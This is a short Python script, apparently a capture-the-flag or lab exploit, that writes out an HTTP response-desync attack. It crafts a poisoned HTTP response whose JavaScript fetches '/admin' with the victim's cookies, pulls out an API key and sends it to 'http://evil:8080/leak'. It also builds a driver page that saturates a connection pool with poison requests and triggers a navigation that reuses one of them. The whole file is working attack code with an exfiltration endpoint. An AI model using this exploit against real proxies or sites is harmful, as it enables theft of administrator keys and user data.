import os
pdir='evil/payloads'
# smuggled doc: TOP-LEVEL :3000 navigation render -> first-party cookie sent -> read /admin key -> exfil
DOC=("<!doctype html><meta charset=utf-8><title>x</title>"
     "<script>"
     "new Image().src='http://evil:8080/leak?DESYNC_NAV_FIRED='+Math.random();"
     "fetch('/admin',{credentials:'include'}).then(r=>r.text()).then(t=>{"
     "var m=t.match(/api-key\">([0-9a-f]{16})/);"
     "new Image().src='http://evil:8080/leak?DESYNCKEY='+(m?m[1]:'nokey_len'+t.length+'_code'+(t.slice(0,20)));"
     "}).catch(e=>{new Image().src='http://evil:8080/leak?DESYNCERR='+encodeURIComponent(String(e).slice(0,50))});"
     "</script><body>poisoned-nav</body>")
docb=DOC.encode()
crafted=("HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\n"
         "Content-Length: "+str(len(docb))+"\r\nCache-Control: no-store\r\n\r\n").encode()+docb
open(os.path.join(pdir,'poison.js'),'wb').write(crafted)
# nav target (only reached if a FRESH socket is used -> proxy fetches evil/nav -> 404; harmless)
open(os.path.join(pdir,'nav'),'w').write("<!doctype html>fresh-socket-no-poison")
# driver: saturate pool with N poison sockets, then meta-refresh navigation reuses one
N=8
poisons="\n".join(f'<script src="/view/evil/poison.js?n={i}"></script>' for i in range(N))
html=("<!doctype html><meta charset=utf-8><body>"
      "<img src='http://evil:8080/leak?driver2=loaded'>\n"+poisons+"\n"
      '<meta http-equiv="refresh" content="2;url=/view/evil/nav">'
      "</body>")
open(os.path.join(pdir,'desync2.html'),'w').write(html)
print("crafted poison.js bytes:",len(crafted),"doc bytes:",len(docb),"N poison:",N)
